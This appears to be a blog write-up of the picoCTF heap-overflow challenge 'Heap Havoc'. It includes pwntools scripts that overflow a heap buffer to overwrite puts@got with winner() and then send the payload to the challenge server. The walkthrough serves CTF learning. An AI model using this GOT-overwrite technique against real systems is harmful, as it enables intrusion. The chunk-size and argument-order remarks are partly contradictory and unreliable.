---
title: "Heap Havoc"
date: 2026-12-30
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 80
arch: "x86"
format: "ELF"
time: "2 hr"
minutes: 120
tags: ["heap", "overflow", "winner", "puts", "got"]
class: ["Heap"]
---
`file vuln`
![screenshot](/img/crackmes/heap-havoc/b2e7d786b3504ea073c212ac7f918b31.png)

`checksec vuln`
![screenshot](/img/crackmes/heap-havoc/ad822b4e29771095262437ccd16660f3.png)

and here is what we get when we launch the program:
![screenshot](/img/crackmes/heap-havoc/38741a2b6220cb50adc05d971aeed31b.png)

and here it is with inputs:
![screenshot](/img/crackmes/heap-havoc/1587b97f66b9898e81016e80f7a94ee3.png)

looking at the source code file, I can see that this binary opens a `flag.txt` file, meaning this is not a challenge where we have to somehow get our own shell

![screenshot](/img/crackmes/heap-havoc/3bf507a50fe9991181e4c284964bb4f3.png)

and it does so in the function called `winner()`

the struct that the program uses for assigning values within the allocated values per name looks like this:
![screenshot](/img/crackmes/heap-havoc/77d2c2b2ae0cdac248f67cc4344786de.png)

and the main `malloc`'s look like this:
![screenshot](/img/crackmes/heap-havoc/b4a4b1f651b41201663d5bd098e90022.png)

Ok so after messing around with the binaries in `stepframe` (that's a project of mine check it out on https://ret2sin.dev/stepframe/) I found out that the heap blocks are 24 bytes:

![screenshot](/img/crackmes/heap-havoc/cef3a19b670f894759d4caf21f300b19.png)

It is also possible to use `ltrace -e malloc ./vuln A B`
![screenshot](/img/crackmes/heap-havoc/6e9359d76a0d8a6d3d2b7f382b0cbae9.png)

and here you can see the same that it also 20 bytes

And if we just send the payload of b'A' * 20 + p32(0x8049206), then we are able to put the `winner()` address on the stack, which is already progress, and `0x8049206` is the address of the `winner` function

so, by writing this script:

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/havoc/vuln')
context.log_level = 'debug'

payload = b'A'*20 + p32(0x8049206)
p = gdb.debug([elf.path, payload, b'arg2'])
p.interactive()
```

I was able to get this output:
![screenshot](/img/crackmes/heap-havoc/e9ab954caaac0452d515da513386dc26.png)

so now, since we literally have the `winner()` function on the stack, we can try to put something into `arg2` to print it out, because the program first reads the `arg1` and then `arg2` so it would make sense to first get the flag on the stack and only then print it out. --- Writing back on this from the future after I solved the challenge, I literally just messed up the arguments here, actually, we put the PUTS first and THEN the `winner()`. This is only the case because if we do it how I originally intended to then it will look like `flag.txt : puts@got`, yeah and that doesn't necessarily look proper. But if we put `puts` first then it will be something like this `puts@got: flag.txt`, that looks more like something that would actually print the flag now. Anyways, back to the writeup

with `objdump -R vuln` I got this:
![screenshot](/img/crackmes/heap-havoc/cd013e67ec2c4a43a5687af50eb04c8a.png)

and here exactly we are looking for `puts()` to print out the flag, and we can find it at `0x804c02c`

So now, (that you have read the paragraph a few seconds ago), the payload turns out to be really simple and looks pretty much like something like this:

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/havoc/vuln')

#0x804c02c puts@got
#0x8049206 winner()
payload = b'A' * 20 + p32(0x804c02c)
win = p32(0x8049206)

p = process([elf.path, payload, win])
p.interactive()
```

and here is what it outputs:
![screenshot](/img/crackmes/heap-havoc/b7d6290775a25f9b32287cb5b5af4db1.png)

and now, to do it over a remote connection we just have to change the local line to a remote connection:

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/havoc/vuln')

#0x804c02c puts@got
#0x8049206 winner()
payload = b'A' * 20 + p32(0x804c02c)
win = p32(0x8049206)

#p = process([elf.path, payload, win])
p = remote('chatelaine.cylabacademy.net', 40221)
p.sendline(payload + b' ' + win)
p.interactive()
```

the remote connection is no longer ./vuln arg1 arg2, we can now send the payload as an input right after launching the program

and the result of the script gives us this:
![screenshot](/img/crackmes/heap-havoc/15de47a2229661f5feaad9e4e0a472e1.png)

Just as an after note, I was literally a quarter step away from getting the flag, but for some reason I decided to send the `winner()` function on the stack first instead of puts, so lesson to self and whoever else is reading this, next time you think you have it right and you debug your own payload and you see that it is right, but you just cant get the flag, sit down and draw out everything that you are sending and / or doing to the binary, it'll make a lot more sense when you see it in front of you rather than in your own head
